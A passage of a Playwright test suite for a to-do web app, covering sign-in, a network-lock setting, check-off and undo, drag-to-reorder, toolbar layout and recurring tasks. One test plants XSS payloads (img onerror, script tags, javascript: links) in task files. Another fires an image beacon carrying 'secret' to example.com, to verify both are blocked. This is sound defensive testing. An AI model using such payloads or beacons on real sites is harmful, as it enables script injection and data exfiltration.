          and "expired" in page.inner_text("#rows") and page.locator("button:has-text('Sign in with Microsoft')").count() == 1, page.inner_text("#rows")[:120])
    check("expired sign-in: no page errors", not errors, errors[:3])
    ctx.close()


def test_hostile_files(browser):
    print("\n[7] Security: hostile task files can't run code (XSS)")
    evil = "<img src=x onerror=\"window.__xss=(window.__xss||0)+1\">"
    files = {
        "evil-title.md": f"---\nid: t-x1\ntitle: '{evil} title'\nstatus: open\nlist: '{evil}List'\norder: 1\n---\n",
        "evil-status.md": f"---\nid: t-x2\ntitle: Evil status\nstatus: '{evil}'\nprefix: '{evil}'\nlist: Evil\norder: 2\nhack: '{evil}'\n---\n",
        "evil-body.md": "---\nid: t-x3\ntitle: Evil body\nstatus: open\nlist: Evil\norder: 3\n---\n"
                        f"Hello {evil}\n\n<script>window.__xss=(window.__xss||0)+100</script>\n\n[click](javascript:window.__xss=1000)\n\n- [ ] {evil} checklist\n",
        "_todo.json": json.dumps({"format": 2, "lists": ["Evil", f"{evil}List"]}),
    }
    fg = FakeGraph(FOLDER, files)
    ctx, page, errors = new_page(browser, phone=True, init=TEST_AUTH + ls_init(**{"todo.source": "onedrive", "todo.list": "Evil"}))
    fg.install(page)
    dialogs = []
    page.on("dialog", lambda d: (dialogs.append(d.message), d.dismiss()))
    page.goto(APP)
    page.wait_for_selector(".row")
    page.wait_for_timeout(500)
    for title in ["Evil status", "Evil body"]:
        row(page, title).locator(".ttl").click()
        page.wait_for_selector("#drawer.open")
        page.wait_for_timeout(800)
        page.click("#d-mode")              # formatted ↔ raw: render both ways
        page.wait_for_timeout(400)
        page.click("#d-mode")
        page.wait_for_timeout(400)
        page.click("#d-close")
        page.wait_for_timeout(300)
    page.click("#list-name")
    page.wait_for_timeout(300)
    page.locator("#modal .pick .go").nth(2).click()   # the folder whose name is the injection (after / (root) and Evil)
    page.wait_for_timeout(500)
    row(page, "title").locator(".row-more").click()
    page.wait_for_timeout(200)
    page.keyboard.press("Escape")
    check("hostile titles, lists, statuses, keys and bodies never execute", not page.evaluate("window.__xss") and not dialogs,
          (page.evaluate("window.__xss"), dialogs))
    check("injected markup is shown as text, not elements", page.locator("#rows img").count() == 0 and "<img" in page.inner_text("#rows"))
    ctx.close()


def test_network_lock(browser):
    print("\n[8] Network lock (Settings): the browser blocks every connection")
    from urllib.parse import urlparse
    attempts = """async () => {
      const out = {};
      try { await fetch('https://graph.microsoft.com/v1.0/me'); out.fetch = 'ALLOWED'; } catch (e) { out.fetch = 'blocked'; }
      await new Promise(r => { const i = new Image(); i.onload = i.onerror = r; i.src = 'https://example.com/beacon.png?d=secret'; setTimeout(r, 1500); });
      try { await fetch('https://www.google-analytics.com/collect?v=1'); out.ga = 'ALLOWED'; } catch (e) { out.ga = 'blocked'; }
      return out; }"""
    for where, url in [("served", APP), ("from disk", (ROOT / "app" / "index.html").resolve().as_uri())]:
        fg = FakeGraph(FOLDER, dict(TEST_FILES))
        ctx, page, errors = new_page(browser, init=ls_init(**{"todo.source": "demo", "todo.netLock": True, "todo.list": "Home"}))
        fg.install(page)
        hosts = set()   # hosts that actually answered (blocked attempts fail with reason "csp" and never get a response)
        ctx.on("response", lambda r: hosts.add(urlparse(r.url).netloc))
        violations = []
        page.expose_function("__cspv", lambda d: violations.append(d))
        page.add_init_script("document.addEventListener('securitypolicyviolation', e => window.__cspv(e.violatedDirective + ' ' + e.blockedURI));")
        page.goto(url)
        page.wait_for_selector(".row")
        res = page.evaluate(attempts)
        page.wait_for_timeout(300)
        outside = {h for h in hosts if h and not h.startswith("localhost")}
        check(f"lock on ({where}): the app still works (demo list loads, scripts and styles load)", page.locator(".row").count() >= 3 and page.evaluate("!!window.toastui && !!window.jsyaml"))
        check(f"lock on ({where}): fetch to Microsoft, image beacon and analytics are all blocked", res == {"fetch": "blocked", "ga": "blocked"} and not outside,
              (res, outside))
        check(f"lock on ({where}): the browser reports the blocks as policy violations", len(violations) >= 3, violations)
        ctx.close()

    # lock off: the same calls go out normally (control)
    fg = FakeGraph(FOLDER, dict(TEST_FILES))
    ctx, page, errors = new_page(browser, init=ls_init(**{"todo.source": "demo", "todo.list": "Home"}))
    fg.install(page)
    page.goto(APP)
    page.wait_for_selector(".row")
    check("lock off (control): the same fetch to Microsoft is allowed", page.evaluate("fetch('https://graph.microsoft.com/v1.0/me').then(r => r.ok)"))
    # the Settings switch turns it on (reload) and disables OneDrive
    page.click("#app-menu")
    page.locator("#pop button", has_text="Settings").click()
    page.check("#m-netlock")
    page.click("#modal button:has-text('Apply')")
    page.wait_for_selector(".row")
    page.wait_for_timeout(300)
    check("Settings switch turns the lock on (after reload)", page.evaluate("!!window.__NETLOCK__"))
    page.click("#app-menu")
    page.locator("#pop button", has_text="Settings").click()
    check("with the lock on, OneDrive can't be chosen", page.is_disabled("input[name=src][value=onedrive]"))
    page.screenshot(path=str(SHOTS / "15-pc-settings-network-lock.png"))
    page.click("#modal button:has-text('Cancel')")
    ctx.close()

    # OneDrive selected but locked → start screen without sign-in, no Microsoft contact
    ctx, page, errors = new_page(browser, init=ls_init(**{"todo.source": "onedrive", "todo.netLock": True}))
    hosts = set()
    ctx.on("request", lambda r: hosts.add(urlparse(r.url).netloc))
    page.goto(APP)
    page.wait_for_selector(".start")
    check("OneDrive + lock: explains the lock, offers no sign-in, contacts nobody", "Network lock is on" in page.inner_text(".start")
          and page.locator("button:has-text('Sign in with Microsoft')").count() == 0 and not {h for h in hosts if h and not h.startswith("localhost")})
    check("network lock: no page errors", not errors, errors[:3])
    ctx.close()


def test_phase4(browser):
    print("\n[9] Phase 4: check-off, done items, delete (R1-12 #3/#8/#14, S-7) + work findings")
    ctx, page, errors = new_page(browser, phone=True, init=ls_init(**{"todo.source": "demo", "todo.list": "Inbox"}))
    page.goto(APP)
    page.wait_for_selector(".row")
    f = lambda name: page.evaluate(f"() => __fget('{name}')?.text")

    # simple check-off: hides, saves done + completed, Undo bar
    today = page.evaluate("() => { const d = new Date(); return d.getFullYear()+'-'+String(d.getMonth()+1).padStart(2,'0')+'-'+String(d.getDate()).padStart(2,'0'); }")
    row(page, "Call insurance agent").locator(".ck").click()
    page.wait_for_timeout(250)
    txt = f("call-insurance-agent.md")
    check("no open subtasks/lines → checks off without asking", page.locator("#modal-bg.on").count() == 0)
    check("checked item disappears (Show done is off by default)", row(page, "Call insurance agent").count() == 0)
    check("file gets status: done and completed: today", "status: done" in txt and f"completed: {today}" in txt, txt[:160])
    check("Undo bar appears", page.locator("#undo.on").count() == 1 and "Call insurance agent" in page.inner_text("#undo-msg"))
    page.screenshot(path=str(SHOTS / "16-phone-undo-bar.png"))
    page.click("#undo-btn")
    page.wait_for_timeout(300)
    txt = f("call-insurance-agent.md")
    check("Undo brings it back as open and removes completed", row(page, "Call insurance agent").count() == 1 and "status: open" in txt and "completed:" not in txt, txt[:160])
    row(page, "Call insurance agent").locator(".ck").click()
    page.wait_for_timeout(5600)
    check("Undo bar disappears after 5 s", page.locator("#undo.on").count() == 0)

    # body checklist lines → dialog → Check all ticks them
    row(page, "Tap a title").locator(".ck").click()
    page.wait_for_selector("#modal-bg.on")
    check("open checklist lines → asks 'Check all / Check only this / Cancel'", "unchecked checklist item" in page.inner_text("#modal") and page.locator("#modal .btns button").count() == 3)
    page.screenshot(path=str(SHOTS / "17-phone-check-all-dialog.png"))
    check_all(page)
    page.wait_for_timeout(300)
    txt = f("try-the-list.md")
    check("Check all ticks every - [ ] line in the notes and checks the task", "- [ ]" not in txt and txt.count("- [x]") == 3 and "status: done" in txt, txt[-200:])
    page.click("#undo-btn")
    page.wait_for_timeout(300)
    txt = f("try-the-list.md")
    check("Undo restores the notes exactly", txt.count("- [ ]") == 2 and "status: open" in txt)

    # subtasks → Check only this leaves them open; Check all checks them
    page.click("#list-name")
    page.locator("#modal .pick .go", has_text="Home").click()
    page.wait_for_timeout(200)
    row(page, "Solar panel cleaning").locator(".ck").click()
    page.wait_for_selector("#modal-bg.on")
    check("open subtasks → dialog names them", "2 open subtasks" in page.inner_text("#modal"))
    page.click("#modal button:has-text('Check only this')")
    page.wait_for_timeout(300)
    check("Check only this: parent done, subtasks stay open", "status: done" in f("solar-panel-cleaning.md") and "status: open" in f("get-quotes.md")
          and "hidden with it" in page.inner_text("#undo-msg"), page.inner_text("#undo-msg"))
    page.click("#undo-btn")
    page.wait_for_timeout(300)
    row(page, "Solar panel cleaning").locator(".ck").click()
    check_all(page)
    page.wait_for_timeout(300)
    check("Check all: parent and open subtasks are all done with completed dates",
          all("status: done" in f(n) and "completed:" in f(n) for n in ["solar-panel-cleaning.md", "get-quotes.md", "compare-inverter-readings.md"]))

    # Show done → see and uncheck; completed removed
    page.click("#app-menu")
    page.locator("#pop button", has_text="Show done").click()
    page.wait_for_timeout(200)
    check("Show done reveals checked items", row(page, "Solar panel cleaning").count() == 1 and row(page, "Water the plants").count() == 1)
    row(page, "Water the plants").locator(".ck").click()
    page.wait_for_timeout(300)
    check("unchecking removes completed (work finding 1)", "status: open" in f("water-plants.md") and "completed:" not in f("water-plants.md"), f("water-plants.md"))

    # editor status change keeps completed in step
    row(page, "Water the plants").locator(".ttl").click()
    page.wait_for_selector("#drawer.open")
    page.wait_for_timeout(300)
    page.click("#d-status")
    page.wait_for_timeout(300)
    check("the editor's status button writes done + completed and closes the editor", f"completed: {today}" in f("water-plants.md") and not page.evaluate("!!__todo.S.editing"))
    page.wait_for_timeout(200)

    # delete a parent: asks about subtasks, deletes all, Undo restores all
    before = {n: f(n) for n in ["solar-panel-cleaning.md", "get-quotes.md", "compare-inverter-readings.md", "export-readings-csv.md"]}
    row(page, "Solar panel cleaning").locator(".row-more").click()
    page.locator("#pop button", has_text="Delete").click()
    check("deleting a parent asks 'Also delete its 3 subtasks?'", "Also delete its 3 subtasks" in page.inner_text("#modal"), page.inner_text("#modal")[:200])
    page.click("#modal button:has-text('Delete all')")
    page.wait_for_timeout(300)
    check("Delete all removes the parent and every subtask", all(f(n) is None for n in before))
    page.click("#undo-btn")
    page.wait_for_timeout(400)
    check("Undo recreates all four files with identical content", all(f(n) == before[n] for n in before) and row(page, "Solar panel cleaning").count() == 1)
    check("phase 4: no page errors", not errors, errors[:3])
    ctx.close()

    # work finding 2: a touchscreen laptop is a PC, not a phone
    ctx = browser.new_context(viewport={"width": 1280, "height": 800}, has_touch=True)
    page = ctx.new_page()
    page.add_init_script(ls_init(**{"todo.source": "demo", "todo.list": "Home"}))
    page.goto(APP)
    page.wait_for_selector(".row")
    fs = page.eval_on_selector(".row .ttl", "t => parseFloat(getComputedStyle(t).fontSize)")
    check("touchscreen laptop gets PC defaults (100 % text)", abs(fs - 16) < 0.1, fs)
    ctx.close()


def test_desktop_site_phone(browser):
    print("\n[10] Phone in Chrome's 'Desktop site' mode (R1-15)")
    stub = r"""(() => { const real = window.matchMedia.bind(window);
      window.matchMedia = q => /any-pointer:\s*fine/.test(q) ? { matches:false, media:q, addEventListener(){}, removeEventListener(){} }
                         : /pointer:\s*coarse/.test(q) ? { matches:true, media:q, addEventListener(){}, removeEventListener(){} } : real(q); })();"""
    ctx = browser.new_context(viewport={"width": 980, "height": 2180}, screen={"width": 412, "height": 915}, has_touch=True,
                              user_agent="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/151.0 Safari/537.36")
    page = ctx.new_page()
    errors = []
    page.on("pageerror", lambda e: errors.append(str(e)))
    page.add_init_script(stub + ls_init(**{"todo.source": "demo", "todo.list": "Home"}))
    page.goto(APP)
    page.wait_for_selector(".row")
    info = page.evaluate("() => ({ phone: __todo.IS_PHONE, zoom: __todo.PAGE_ZOOM, w: document.body.offsetWidth, vis: Math.round(document.body.getBoundingClientRect().width) })")
    check("detected as a phone despite the PC label", info["phone"], info)
    check("page scales up to fit the real screen (980 / 412): lays out 412 wide, fills the 980 view", abs(info["zoom"] - 980 / 412) < 0.01 and abs(info["w"] - 412) < 3 and abs(info["vis"] - 980) < 3, info)
    fs = page.eval_on_selector(".row .ttl", "t => parseFloat(getComputedStyle(t).fontSize)")
    check("phone text size (125 %) applies", abs(fs - 20) < 0.1, fs)
    check("phone header applies (no version label) even though Chrome reports a wide screen", not page.locator("#ver").is_visible())
    page.locator(".row .row-more").first.click()
    pb = page.locator("#pop").bounding_box()
    check("menus stay on screen when scaled", pb and pb["x"] >= 0 and pb["x"] + pb["width"] <= 981, pb)
    page.screenshot(path=str(SHOTS / "18-phone-desktop-site-mode.png"))
    check("desktop-site phone: no page errors", not errors, errors[:3])
    ctx.close()
    # control: a touch laptop (touch + trackpad) stays a PC, no scaling
    ctx = browser.new_context(viewport={"width": 1280, "height": 800}, screen={"width": 1280, "height": 800}, has_touch=True)
    page = ctx.new_page()
    page.add_init_script(ls_init(**{"todo.source": "demo"}))
    page.goto(APP)
    page.wait_for_selector(".row")
    info = page.evaluate("() => ({ phone: __todo.IS_PHONE, zoom: __todo.PAGE_ZOOM })")
    check("touch laptop: still a PC, not scaled", not info["phone"] and info["zoom"] == 1, info)
    ctx.close()

    # R2-6: replay Geoff's phone diagnostics. This phone reports a fine pointer even in phone mode, but nothing hovers.
    def media(**m):
        js = ", ".join(f"[{q!r}, {str(v).lower()}]" for q, v in m.items())
        return r"""(() => { const real = window.matchMedia.bind(window), fake = new Map([%s]);
          window.matchMedia = q => { const k = q.replace(/[()\s]/g, ''); return fake.has(k) ? { matches:fake.get(k), media:q, addEventListener(){}, removeEventListener(){} } : real(q); }; })();""" % js
    phone_media = media(**{"pointer:coarse": True, "pointer:fine": False, "any-pointer:fine": True, "any-pointer:coarse": True,
                           "hover:hover": False, "any-hover:hover": False})
    def device(viewport, screen, ua, stub, touch=True):
        c = browser.new_context(viewport=viewport, screen=screen, has_touch=touch, user_agent=ua)
        p = c.new_page(); errs = []; p.on("pageerror", lambda e: errs.append(str(e)))
        p.add_init_script(stub + ls_init(**{"todo.source": "demo", "todo.list": "Home"}))
        p.goto(APP); p.wait_for_selector(".row")
        return c, p, errs, p.evaluate("() => ({ phone: __todo.IS_PHONE, zoom: __todo.PAGE_ZOOM, w: document.body.offsetWidth })")
    desk_ua = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/155.0.0.0 Safari/537.36"
    ctx, page, errs, info = device({"width": 979, "height": 1972}, {"width": 339, "height": 727}, desk_ua, phone_media)
    check("R2-6: phone that reports a fine pointer, started in desktop-site mode → phone", info["phone"], info)
    check("…scaled back to the real screen (979 / 339), lays out 339 wide", abs(info["zoom"] - 979 / 339) < 0.01 and abs(info["w"] - 339) < 3, info)
    check("…phone header (no version label)", not page.locator("#ver").is_visible())
    check("…no page errors", not errs, errs[:3])
    ctx.close()
    ctx, page, errs, info = device({"width": 338, "height": 682}, {"width": 339, "height": 727},
        "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/155.0.0.0 Mobile Safari/537.36", phone_media)
    check("R2-6: the same phone in a normal start → phone, not scaled", info["phone"] and info["zoom"] == 1, info)
    ctx.close()
    laptop_media = media(**{"pointer:coarse": True, "pointer:fine": False, "any-pointer:fine": True, "any-pointer:coarse": True,
                            "hover:hover": False, "any-hover:hover": True})
    ctx, page, errs, info = device({"width": 1280, "height": 800}, {"width": 1280, "height": 800}, desk_ua, laptop_media)
    check("R2-6: touch laptop used by touch (trackpad can hover) → still a PC", not info["phone"] and info["zoom"] == 1, info)
    ctx.close()
    ctx, page, errs, info = device({"width": 1024, "height": 600}, {"width": 1024, "height": 600}, desk_ua, laptop_media)
    check("R2-6: small touch laptop with a trackpad → still a PC", not info["phone"] and info["zoom"] == 1, info)
    ctx.close()


def test_phase5(browser):
    print("\n[11] Phase 5: long-press move (R1-12 #13)")
    ctx, page, errors = new_page(browser, phone=True, init=ls_init(**{"todo.source": "demo", "todo.list": "Home"}))
    page.goto(APP)
    page.wait_for_selector(".row")
    cdp = ctx.new_cdp_session(page)
    fm = lambda name, key: page.evaluate(f"() => {{ const t = __todo.all().find(x => (x.file === '{name}' || x.file.endsWith('/{name}'))); return t ? t['{key}'] : null; }}")
    titles = lambda: page.eval_on_selector_all(".row .ttl", "ts => ts.map(t => t.textContent.trim())")

    def center(title, frac=0.5, x=150):
        b = row(page, title).bounding_box()
        return x, b["y"] + b["height"] * frac

    def long_drag(src, ty, dx_end=0, hold=550, steps=10):
        """hold the row, move straight to y = ty, then dx_end sideways (R2-36: right = subtask, left = out a level)"""
        x, y = center(src)
        cdp.send("Input.dispatchTouchEvent", {"type": "touchStart", "touchPoints": [{"x": x, "y": y}]})
        page.wait_for_timeout(hold)
        for i in range(1, steps + 1):
            cdp.send("Input.dispatchTouchEvent", {"type": "touchMove", "touchPoints": [{"x": x, "y": y + (ty - y) * i / steps}]})
            page.wait_for_timeout(25)
        for i in range(1, 7):
            cdp.send("Input.dispatchTouchEvent", {"type": "touchMove", "touchPoints": [{"x": x + dx_end * i / 6, "y": ty}]})
            page.wait_for_timeout(25)
        page.wait_for_timeout(200)
        hint = page.inner_text("#drag-hint") if page.locator("#drag-hint.on").count() else ""
        gap = page.locator("#rows .row.drag-ph").count()
        cdp.send("Input.dispatchTouchEvent", {"type": "touchEnd", "touchPoints": []})
        page.wait_for_timeout(500)
        return hint, gap
    depth = lambda title: row(page, title).get_attribute("data-depth")

    # A: below a task, then drag right → its subtask (R2-36); the task itself sits in the gap while dragging
    hint, gap = long_drag("Fix gate latch", center("Solar panel cleaning", 0.8)[1], dx_end=50)
    check("R2-36: while dragging, the task sits in a gap in the list", gap == 1, gap)
    check("below a task + drag right makes it a subtask", fm("fix-gate-latch.md", "parent") == "t-s05", (fm("fix-gate-latch.md", "parent"), hint))
    check("the hint said what would happen", "Subtask of" in hint, hint)
    check("it now counts in the parent's badge (0/3) and shows under it", row(page, "Solar panel cleaning").locator(".badge").inner_text() == "0/3"
          and depth("Fix gate latch") == "1", titles())
    check("Undo offered after a move", page.locator("#undo.on").count() == 1)
    page.click("#undo-btn")
    page.wait_for_timeout(400)
    check("Undo puts it back at the top level", fm("fix-gate-latch.md", "parent") == "" and depth("Fix gate latch") == "0")

    # B: over a task's upper half → placed above it
    first = titles()[0]
    long_drag("A deliberately long", center(first, 0.2)[1])
    check("over a task's upper half places it above", titles()[0].startswith("A deliberately long"), titles())

    # C: below its old parent's family, drag left → out one level
    if row(page, "Get three cleaning quotes").count() == 0:
        row(page, "Solar panel cleaning").locator(".badge").click(); page.wait_for_timeout(200)
    last = titles()[-1]
    hint, _ = long_drag("Get three cleaning quotes", center(last, 0.9)[1] + 30, dx_end=-110)
    check("dragging left moves a subtask out one level", fm("get-quotes.md", "parent") == "", (fm("get-quotes.md", "parent"), hint))
    check("…placed after its old parent", fm("get-quotes.md", "order") > fm("solar-panel-cleaning.md", "order"), titles())

    # D: subtasks travel with their parent (their parent: links don't change); they're out of the way while dragging
    hint, _ = long_drag("Solar panel cleaning", center("Fix gate latch", 0.8)[1], dx_end=50)
    check("moving a parent: its subtasks come along (parent links unchanged)", fm("solar-panel-cleaning.md", "parent") == "t-s03"
          and fm("compare-inverter-readings.md", "parent") == "t-s05", hint)

    # E: a quick tap still opens the editor; a swipe still scrolls (no drag)
    row(page, "Fix gate latch").locator(".ttl").click()
    page.wait_for_selector("#drawer.open")
    check("a normal tap still opens the editor", True)
    page.click("#d-close")
    page.wait_for_timeout(300)
    x, y = center("Fix gate latch")
    cdp.send("Input.dispatchTouchEvent", {"type": "touchStart", "touchPoints": [{"x": x, "y": y}]})
    for i in range(1, 6):
        cdp.send("Input.dispatchTouchEvent", {"type": "touchMove", "touchPoints": [{"x": x, "y": y - i * 12}]})
        page.wait_for_timeout(15)
    page.wait_for_timeout(600)
    cdp.send("Input.dispatchTouchEvent", {"type": "touchEnd", "touchPoints": []})
    check("moving before the long-press finishes is a scroll, not a drag", page.locator("#rows .drag-ph").count() == 0 and not page.evaluate("__todo.S.moving"))
    page.screenshot(path=str(SHOTS / "19-phone-after-moves.png"))
    check("phase 5 (touch): no page errors", not errors, errors[:3])
    ctx.close()

    # F: PC mouse long-press
    ctx, page, errors = new_page(browser, init=ls_init(**{"todo.source": "demo", "todo.list": "Rental"}))
    page.goto(APP)
    page.wait_for_selector(".row")
    b1 = row(page, "Replace HVAC filter").bounding_box(); b0 = row(page, "Tenant lease renewal").bounding_box()
    page.mouse.move(200, b1["y"] + b1["height"] / 2)
    page.mouse.down()
    page.mouse.move(200, b0["y"] + 4, steps=8)          # PC: press and drag right away, no hold
    page.wait_for_timeout(100)
    page.screenshot(path=str(SHOTS / "20-pc-dragging.png"))
    page.mouse.up()
    page.wait_for_timeout(400)
    first = page.eval_on_selector(".row .ttl", "t => t.textContent.trim()")
    check("PC: mouse long-press drag reorders too", first == "Replace HVAC filter", first)
    check("phase 5 (mouse): no page errors", not errors, errors[:3])
    ctx.close()


def test_indent_saveclose(browser):
    print("\n[12] Subtask checkboxes indent with their titles; Save & close (R1-3)")
    ctx, page, errors = new_page(browser, phone=True, init=ls_init(**{"todo.source": "demo", "todo.list": "Home", "todo.showDone": True}))
    page.goto(APP)
    page.wait_for_selector(".row")
    row(page, "Solar panel cleaning").locator(".badge").click()
    row(page, "Compare inverter readings").locator(".badge").click()
    page.wait_for_timeout(200)
    def geo(title):
        r = row(page, title)
        bx = r.locator(".pfx").bounding_box(); tx = r.locator(".ttl").bounding_box()
        return bx["x"], tx["x"] - (bx["x"] + bx["width"])
    p0, g0 = geo("Solar panel cleaning"); p1, g1 = geo("Get three cleaning quotes"); p2, g2 = geo("Export last 90 days")
    step = 22 * 1.25
    check("each subtask level moves its checkbox right by one indent step", abs((p1 - p0) - step) < 1 and abs((p2 - p1) - step) < 1, (p0, p1, p2))
    check("checkbox-to-title gap is the same at every level", abs(g0 - g1) < 1 and abs(g1 - g2) < 1, (g0, g1, g2))
    page.screenshot(path=str(SHOTS / "21-phone-indented-subtasks.png"))
    page.locator("#scroller").evaluate("s => s.scrollLeft = 300")
    page.wait_for_timeout(150)
    p1s, _ = geo("Get three cleaning quotes")
    check("while scrolled sideways, a subtask's checkbox stays at its indent", abs(p1s - p1) < 1.5, (p1, p1s))
    page.locator("#scroller").evaluate("s => s.scrollLeft = 0")

    # Save & close
    row(page, "Fix gate latch").locator(".ttl").click()
    page.wait_for_selector("#drawer.open")
    page.wait_for_timeout(300)
    check("editor shows Save and Save & close", page.locator("#d-save").is_visible() and page.locator("#d-saveclose").is_visible())
    page.screenshot(path=str(SHOTS / "22-phone-editor-save-close.png"))
    page.fill("#f-title", "Fix gate latch (saved and closed)")
    page.click("#d-saveclose")
    page.wait_for_timeout(400)
    txt = page.evaluate("() => __fget('fix-gate-latch.md').text")
    check("Save & close saves the file and closes the editor", "saved and closed" in txt and page.locator("#drawer.open").count() == 0, txt[:120])
    row(page, "Water the plants").locator(".ttl").click()
    page.wait_for_selector("#drawer.open")
    page.wait_for_timeout(300)
    page.click("#d-saveclose")
    page.wait_for_timeout(300)
    check("Save & close with no changes just closes", page.locator("#drawer.open").count() == 0)
    check("indent/save-close: no page errors", not errors, errors[:3])
    ctx.close()
    # phone editor header: one line, no wrapping, even on a narrow phone at the largest text size
    ctx = browser.new_context(viewport={"width": 360, "height": 800}, is_mobile=True, has_touch=True, user_agent="Mozilla/5.0 (Linux; Android 14) Mobile Safari/537.36")
    page = ctx.new_page()
    page.add_init_script(ls_init(**{"todo.source": "demo", "todo.list": "Home", "todo.textSize": 175}))
    page.goto(APP)
    page.wait_for_selector(".row")
    page.locator(".row .ttl").first.click(position={"x": 12, "y": 12})   # not its middle: a date with a year ("12/31/26", in early January) can reach it at 175 %
    page.wait_for_selector("#drawer.open")
    page.wait_for_timeout(300)
    page.fill("#f-title", "edited")
    r = page.evaluate("""() => { const hd = document.querySelector('.d-head'); const bs = [...hd.querySelectorAll('button')].filter(b => b.offsetParent);
      return { oneRow: new Set(bs.map(b => Math.round(b.getBoundingClientRect().top))).size === 1, fits: hd.scrollWidth <= hd.clientWidth + 1,
               label: document.querySelector('#d-saveclose').textContent }; }""")
    check("phone editor buttons fit on one line at 360 px and 175 % ('Save & close' unwrapped)", r["oneRow"] and r["fits"] and r["label"] == "Save & close", r)
    order = page.evaluate("""() => [...document.querySelectorAll('.toastui-editor-defaultUI-toolbar > div button')].filter(b => b.offsetWidth > 0)
        .map(b => [...b.classList].find(c => !['toastui-editor-toolbar-icons','active'].includes(c)))""")
    check("phone toolbar is exactly: Checklist, Bullet, Outdent, Indent, Inline code, More, Bigger notes (at 360 px, 175 %)",
          order == ["task-list", "bullet-list", "outdent", "indent", "code", "app-more", "app-expand"], order)
    xs = page.evaluate("""() => [...document.querySelectorAll('.toastui-editor-defaultUI-toolbar > div button')].filter(b => b.offsetWidth > 0)
        .map(b => { const r = b.getBoundingClientRect(); return [r.left + r.width / 2, r.right]; })""")
    gaps = [round(xs[i + 1][0] - xs[i][0], 1) for i in range(len(xs) - 1)]
    check("the seven buttons are evenly spaced and on screen", max(gaps) - min(gaps) < 3 and xs[-1][1] <= 360, gaps)
    page.screenshot(path=str(SHOTS / "23-phone-editor-toolbar.png"))
    page.locator(".app-more").click()
    page.wait_for_timeout(200)
    menu = page.eval_on_selector_all("#pop .phdr, #pop button", "els => els.map(e => e.textContent)")
    check("More menu is grouped: Text style / Headings / Lists / Insert", menu == ["Text style", "Bold", "Italic", "Strikethrough", "Headings", "Heading 1", "Heading 2",
          "Heading 3", "Lists", "Numbered list", "Insert", "Link…", "Quote", "Horizontal line", "Table…", "Code block"], menu)
    pb = page.locator("#pop").bounding_box()
    check("More menu is fully on screen", pb["x"] >= 0 and pb["x"] + pb["width"] <= 360, pb)
    page.screenshot(path=str(SHOTS / "24-phone-editor-more-menu.png"))
    page.keyboard.press("Escape")
    ctx.close()

    # every More item really formats (markdown mode makes results easy to read back)
    ctx, page, errors = new_page(browser, phone=True, init=ls_init(**{"todo.source": "demo", "todo.list": "Home", "todo.mode": "markdown"}))
    page.goto(APP)
    page.wait_for_selector(".row")
    page.locator(".row .ttl").first.click()
    page.wait_for_selector("#drawer.open")
    page.wait_for_timeout(400)
    def apply(label, *, dialog=None):
        page.evaluate("() => { __todo.S.editor.setMarkdown('hello world'); __todo.S.editor.focus(); __todo.S.editor.setSelection([1, 1], [1, 12]); }")
        page.locator(".app-more").click()
        page.locator("#pop button", has_text=label).click()
        if dialog:
            dialog()
        page.wait_for_timeout(150)
        return page.evaluate("() => __todo.S.editor.getMarkdown()")
    res = {
        "Bold": apply("Bold"), "Italic": apply("Italic"), "Strikethrough": apply("Strikethrough"), "Heading 2": apply("Heading 2"),
        "Numbered list": apply("Numbered list"), "Quote": apply("Quote"), "Horizontal line": apply("Horizontal line"), "Code block": apply("Code block"),
        "Link…": apply("Link…", dialog=lambda: (page.fill("#m-lurl", "https://example.com"), page.click("#modal button:has-text('Insert')"))),
        "Table…": apply("Table…", dialog=lambda: page.click("#modal button:has-text('Insert')")),
    }
    expect = {"Bold": "**hello world**", "Italic": "*hello world*", "Strikethrough": "~~hello world~~", "Heading 2": "## hello world",
              "Numbered list": "1. hello world", "Quote": "> hello world", "Code block": "```", "Link…": "](https://example.com)", "Table…": "|"}
    bad = {k: v for k, v in res.items() if k in expect and expect[k] not in v}
    check("every More item formats the text (bold, italic, strike, heading, numbered, quote, code block, link, table)", not bad, bad)
    check("horizontal line inserts a divider", any(s in res["Horizontal line"] for s in ("***", "---", "___")), res["Horizontal line"])
    check("toolbar formatting: no page errors", not errors, errors[:3])
    ctx.close()


def test_pc_toolbar(browser):
    print("\n[13] PC editor toolbar: the phone's order, as many extras as fit, the rest under More")
    for w, mode, hidden in [(1280, "wysiwyg", ["Horizontal line", "Table…", "Code block"]), (1280, "markdown", ["Horizontal line", "Table…", "Code block"]),
                             (700, "wysiwyg", ["Quote", "Horizontal line", "Table…", "Code block"])]:   # R2-6: ⤢ Bigger notes takes the last slot
        ctx, page, errors = new_page(browser, init=ls_init(**{"todo.source": "demo", "todo.list": "Home", "todo.mode": mode}))
        page.set_viewport_size({"width": w, "height": 800})
        page.goto(APP)
        page.wait_for_selector(".row")
        page.locator(".row .ttl").first.click()
        page.wait_for_selector("#drawer.open")
        page.wait_for_timeout(600)
        vis = page.evaluate("""() => [...document.querySelectorAll('.toastui-editor-defaultUI-toolbar > .toastui-editor-toolbar-group button')].filter(b => b.offsetWidth > 0)
            .map(b => [...b.classList].find(c => c !== 'toastui-editor-toolbar-icons' && c !== 'active'))""")
        lib_more = page.evaluate("() => [...document.querySelectorAll('#editor .toastui-editor-toolbar-icons.more')].some(b => b.offsetWidth > 0)")
        check(f"PC {w}px {mode}: starts Checklist, Bullet, Outdent, Indent, Inline code; ends with More, Bigger notes", vis[:5] == ["task-list", "bullet-list", "outdent", "indent", "code"] and vis[-2:] == ["app-more", "app-expand"], vis)
        check(f"PC {w}px {mode}: the library never hides buttons on its own", not lib_more)
        page.locator(".app-more").click()
        page.wait_for_timeout(200)
        menu = page.eval_on_selector_all("#pop button", "bs => bs.map(b => b.textContent)")
        check(f"PC {w}px {mode}: More lists exactly what didn't fit ({', '.join(hidden)})", menu == hidden, menu)
        page.keyboard.press("Escape")
        check(f"PC {w}px {mode}: no page errors", not errors, errors[:3])
        ctx.close()


def test_recurring(browser):
    print("\n[14] Recurring tasks (R2-1)")
    import datetime as _dt
    ctx, page, errors = new_page(browser, phone=True, init=ls_init(**{"todo.source": "demo", "todo.list": "Rental", "todo.showDone": True}))
    page.goto(APP)
    page.wait_for_selector(".row")

    # --- the date engine, with a fixed "today" (Tue 2026-10-20) ---
    T = "2026-10-20"
    cases = [
        ("daily", "2026-10-20", "2026-10-21", "daily, due today"),
        ("daily", "2026-10-15", "2026-10-21", "daily, overdue, skip missed → after today"),
